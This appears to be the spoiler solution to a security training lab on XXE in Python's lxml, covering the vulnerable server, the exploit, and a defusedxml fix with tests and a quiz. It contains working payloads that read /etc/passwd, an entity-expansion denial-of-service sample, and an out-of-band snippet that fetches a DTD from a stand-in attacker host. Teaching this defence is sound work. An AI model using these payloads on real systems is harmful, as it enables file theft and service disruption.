# Solution — Lab 07.5 XXE: XML external entities with lxml

> **Spoiler warning.** This is the complete answer. Try the hint in [LAB.md](LAB.md) first.
> **Time to follow along:** 30–45 min · **Where to run it:** Linux/macOS with Python 3. Needs `lxml` and `defusedxml`, so use the lab venv.
> All commands are run from the lab directory unless stated otherwise:
> `modules/07-injection/labs/xxe-lxml`
>
> First-time setup (also done by `test.sh`):
> ```bash
> python3 -m venv .venv && .venv/bin/pip install -r requirements.txt
> ```
> Outputs were captured with lxml 6.2.1, defusedxml 0.7.1, container running as root.

---

## 1. The bug in one paragraph

`vulnerable/server.py` line 24 builds an lxml parser with `etree.XMLParser(load_dtd=True, resolve_entities=True, no_network=False)`. Those flags tell lxml to process the document's DTD, expand entities, and fetch external resources. An attacker's XML can then declare `<!ENTITY xxe SYSTEM "file:///etc/passwd">`; while building the tree, lxml reads that file and substitutes its contents wherever `&xxe;` appears. The app echoes `<item>` back (line 47–49), so the file's contents come straight out in the response. The same mechanism enables SSRF (`SYSTEM "http://..."`) and entity-expansion DoS ("billion laughs").

## 2. Background you need

Read [Module 07 README, §7 XML external entities (XXE)](../../README.md#7-xml-external-entities-xxe), and the honest per-parser table in [LAB.md](LAB.md).

Key points:
- **Entities are a macro system** declared in the `<!DOCTYPE ...>` (the DTD). `<!ENTITY x "hi">` is internal (the replacement text is literal). `<!ENTITY x SYSTEM "uri">` is *external*: the replacement text is **the contents of that URI** (`file://`, `http://`, sometimes `ftp://`, `php://`, `jar:`).
- **Modern Python is usually safe by default.** stdlib expat never fetches external entities; lxml ≥ 5 defaults to `resolve_entities='internal'`. XXE here exists only because the code *explicitly turned it on* — a very common copy-paste "to make entities work". (Java `DocumentBuilderFactory` and older stacks were dangerous by default.)

```
  attacker XML                           lxml parser (load_dtd, resolve_entities)
  ┌──────────────────────────────────┐   build tree
  │ <!DOCTYPE order [                 │    │ sees ENTITY xxe SYSTEM "file:///etc/passwd"
  │   <!ENTITY xxe SYSTEM             │    │ fetches that URI  ── open("/etc/passwd")
  │     "file:///etc/passwd"> ]>      │    │ substitutes contents for &xxe;
  │ <order><item>&xxe;</item></order> │    ▼
  └──────────────────────────────────┘   <item> now contains /etc/passwd
                                          app echoes it → file leaked
```

## 3. Step-by-step walkthrough

### Step 1 — Start the server and send a valid order

```bash
# dir: modules/07-injection/labs/xxe-lxml
.venv/bin/python vulnerable/server.py 19075 &
echo $!
curl -s localhost:19075/import -d '<order><item>Teapot</item><qty>2</qty></order>'
```
```
Imported 2 x Teapot
```

### Step 2 — Confirm the DTD is processed (internal entity)

```bash
curl -s localhost:19075/import -d '<?xml version="1.0"?><!DOCTYPE order [ <!ENTITY x "hi-there"> ]><order><item>&x;</item><qty>1</qty></order>'
```
```
Imported 1 x hi-there
```
**What it means:** `&x;` expanded to `hi-there`. The parser reads and acts on the DOCTYPE — the precondition for XXE. (stdlib expat would have errored on an undefined entity instead.)

### Step 3 — External entity: read `/etc/passwd`

Write the payload to a file so curl sends it byte-for-byte:
```bash
cat > /tmp/xxe.xml <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE order [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<order><item>&xxe;</item><qty>1</qty></order>
EOF
curl -s localhost:19075/import --data-binary @/tmp/xxe.xml | head -4
```
```
Imported 1 x root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
```
**That's XXE.** The server read `/etc/passwd` and returned it inside the "Imported ... x <item>" message.

### Step 4 — Blind XXE and DoS, conceptually (LAB.md Step 3)

If `<item>` were *not* echoed, you couldn't read the file directly. Two standard escalations:
- **Out-of-band (OOB):** a parameter entity loads an attacker-hosted DTD that packs the file contents into a URL the attacker's server receives:
  ```xml
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd SYSTEM "http://attacker/evil.dtd">  %dtd;
  ```
- **Error-based:** force the file contents into a parser error message (e.g. a `SYSTEM` reference to a path built from the file), which the app may log or return.

And entity-expansion DoS ("billion laughs") needs no external fetch at all — nested internal entities multiply:
```bash
cat > /tmp/laughs.xml <<'EOF'
<?xml version="1.0"?>
<!DOCTYPE order [ <!ENTITY a "AAAAAAAAAA"> <!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">
 <!ENTITY c "&b;&b;&b;&b;&b;&b;&b;&b;&b;&b;"> ]>
<order><item>&c;</item></order>
EOF
curl -s localhost:19075/import --data-binary @/tmp/laughs.xml | head -c 60; echo
```
```
Imported 1 x AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```
3 levels × 10 = 1000 `A`s here; a real attack uses ~9 levels for 10⁹ and exhausts memory.

### Step 5 — Run the exploit script, then stop the server

```bash
.venv/bin/python exploit/exploit.py 19075; echo "exit code: $?"
```
```
[xxe file read] 200: 'Imported 1 x root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n...'
[entity expansion, 1000x] 200: 1013 bytes back (a real billion-laughs uses 10^9)
EXPLOIT SUCCEEDED (read /etc/passwd via external entity)
exit code: 0
```
```bash
kill %1
```

## 4. The exploit, explained

```python
XXE = """<?xml version="1.0"?>
<!DOCTYPE order [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<order><item>&xxe;</item><qty>1</qty></order>"""
```
- `<!DOCTYPE order [ ... ]>` — an inline DTD.
- `<!ENTITY xxe SYSTEM "file:///etc/passwd">` — declares `xxe`; `SYSTEM` + a `file://` URI means "replacement text = contents of that file".
- `&xxe;` inside `<item>` — where the contents get spliced, which the app echoes.

```python
st, body = post(port, XXE)
leaked = "root:" in body
```
Success = the `/etc/passwd` marker `root:` is in the response.

```python
BILLION_LAUGHS_SMALL = """...<!ENTITY a "AAAAAAAAAA"> <!ENTITY b "&a;x10"> <!ENTITY c "&b;x10">...
<order><item>&c;</item></order>"""
st2, body2 = post(port, BILLION_LAUGHS_SMALL)
```
A deliberately tiny (1000×) expansion probe, to show the mechanism without actually DoSing the lab. It doesn't affect the exit code.

The `--legit` mode posts a normal order and checks it returns `Imported 2 x Teapot`, so a fix that broke normal parsing would be caught.

## 5. The fix, explained

Key diff (`diff -u vulnerable/server.py patched/server.py`):

```diff
-from lxml import etree
+import defusedxml.ElementTree as SafeET
+from defusedxml import DefusedXmlException

-PARSER = etree.XMLParser(load_dtd=True, resolve_entities=True, no_network=False)  # BUG
+MAX_BODY = 64 * 1024
 ...
-        data = self.rfile.read(int(self.headers.get("Content-Length", 0)))
+        n = int(self.headers.get("Content-Length", 0))
+        if n > MAX_BODY:
+            return self.send(413, "too large")
+        data = self.rfile.read(n)
         try:
-            root = etree.fromstring(data, PARSER)
-        except etree.XMLSyntaxError as e:
-            return self.send(400, f"bad xml: {e}")
+            root = SafeET.fromstring(data, forbid_dtd=True)
+        except DefusedXmlException as e:
+            return self.send(400, f"rejected: {type(e).__name__}")
+        except SafeET.ParseError:
+            return self.send(400, "bad xml")
```

| Change | Why it closes the hole |
|---|---|
| **`defusedxml` with `forbid_dtd=True`** | defusedxml hooks the expat callbacks. On seeing a `<!DOCTYPE>`, it raises `DTDForbidden` *during parsing*, before any entity is declared, fetched or expanded. No DTD → no entities → no file read, no SSRF, no billion-laughs. The app never needed a DTD, so rejecting them costs nothing. |
| **`MAX_BODY` cap** | Bounds input size (defence in depth against resource exhaustion). |
| **Specific exceptions, generic messages** | `rejected: DTDForbidden` / `bad xml` instead of leaking parser internals. |

The patch's docstring also notes the **lxml-only alternative**, if you can't add defusedxml:
```python
etree.XMLParser(resolve_entities=False, load_dtd=False, no_network=True, huge_tree=False)
# and reject any document that contains a DOCTYPE at all
```

**Proof the patch rejects every attack before expansion:**
```bash
.venv/bin/python patched/server.py 19075 &
curl -s localhost:19075/import -d '<order><item>Teapot</item><qty>2</qty></order>'; echo        # legit
curl -s localhost:19075/import --data-binary @/tmp/xxe.xml; echo                                 # file read
curl -s localhost:19075/import --data-binary @/tmp/laughs.xml; echo                              # DoS
curl -s localhost:19075/import -d '<?xml version="1.0"?><!DOCTYPE order [ <!ENTITY x "hi"> ]><order><item>&x;</item></order>'; echo   # even internal
kill %1
```
```
Imported 2 x Teapot
rejected: DTDForbidden
rejected: DTDForbidden
rejected: DTDForbidden
```
Note the last line: even a harmless *internal* entity is refused, because any DOCTYPE is blocked. That's fine — this API doesn't use DTDs.

**What it still does NOT cover:**
- **XInclude** (`<xi:include href="file:///etc/passwd" parse="text"/>`) is a separate feature. defusedxml's stdlib parsers don't process it, but lxml does if you call `.xinclude()` — so don't.
- **XSLT from users is code** — never run attacker-supplied stylesheets.
- **Other components with their own XML parsers**: SVG/Office/PDF uploads handled by ImageMagick, LibreOffice, SAML libraries, etc., each need their own XXE hardening.
- Signing/size limits don't replace disabling DTDs.

## 6. Verify

```bash
# dir: modules/07-injection/labs/xxe-lxml   (stop any server on 19075 first)
bash test.sh; echo "exit code: $?"
```
Real output (trimmed):
```
== exploit vs vulnerable ==
[xxe file read] 200: 'Imported 1 x root:x:0:0:root:/root:/bin/bash\n...'
[entity expansion, 1000x] 200: 1013 bytes back (a real billion-laughs uses 10^9)
EXPLOIT SUCCEEDED (read /etc/passwd via external entity)
== exploit vs patched ==
[xxe file read] 400: 'rejected: DTDForbidden'
[entity expansion, 1000x] 400: 22 bytes back (a real billion-laughs uses 10^9)
EXPLOIT FAILED
== functional check vs patched ==
legit -> 200 Imported 2 x Teapot
PASS: exploit succeeds on vulnerable, fails on patched
exit code: 0
```

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `ModuleNotFoundError: lxml` / `defusedxml` | Ran with system `python3` | Use `.venv/bin/python`; create the venv first |
| XXE returns `bad xml` on the vulnerable server | curl reformatted the body or dropped newlines | Send from a file with `--data-binary @file`, not `-d` |
| File read "works" but shows nothing | The target file is empty or unreadable by the server user | Try `file:///etc/hostname`; remember the lab runs as root |
| `Imported 1 x None` | Your XML has no `<item>` or the entity failed | Keep `<item>&xxe;</item>`; check the entity name matches |
| On your machine the attack fails by default | You have lxml ≥ 5 and didn't set the dangerous flags | That's the point of the honest table; the lab sets them on purpose |
| Patched server rejects a legitimate entity you wanted | Any DOCTYPE is forbidden | This API doesn't need DTDs; if yours does, you need a different, carefully bounded design |
| `Address already in use` | Old server still on 19075 | `kill %1` or `pkill -f "server.py 19075"` |

## 8. Check your understanding

1. What does `SYSTEM "file:///etc/passwd"` in an entity declaration tell the parser to do?
   <details><summary>Answer</summary>Treat the entity's replacement text as the <em>contents of that URI</em>. With external resolution enabled, the parser opens the file and substitutes its bytes wherever the entity is referenced.</details>

2. Is a default Python 3 install vulnerable to XXE out of the box? Explain.
   <details><summary>Answer</summary>Generally no. stdlib expat (`xml.etree`, minidom) never fetches external entities, and lxml ≥ 5 uses <code>resolve_entities='internal'</code>. XXE here comes from explicitly enabling <code>load_dtd</code>/<code>resolve_entities</code> or from old pinned versions. Java and older stacks were vulnerable by default.</details>

3. How could you exfiltrate a file if the application did not echo `<item>` back?
   <details><summary>Answer</summary>Out-of-band: a parameter entity reads the file and an attacker-hosted external DTD packs the contents into a URL the attacker's server logs. Or error-based: coerce the file contents into a parser error that gets returned or logged.</details>

4. Why does `forbid_dtd=True` stop billion-laughs as well as file reads?
   <details><summary>Answer</summary>Entity declarations live in the DTD. Forbidding any DOCTYPE means no entities can be declared at all, so there's nothing to expand (DoS) and nothing to resolve externally (file read / SSRF).</details>

5. The patch forbids even internal entities. Is that too strict?
   <details><summary>Answer</summary>Not for this API — it never uses DTDs, so rejecting them is free and maximally safe. If an application genuinely needs internal entities, you'd allow the DTD but disable external resolution and set strict expansion limits, which is harder to get right.</details>
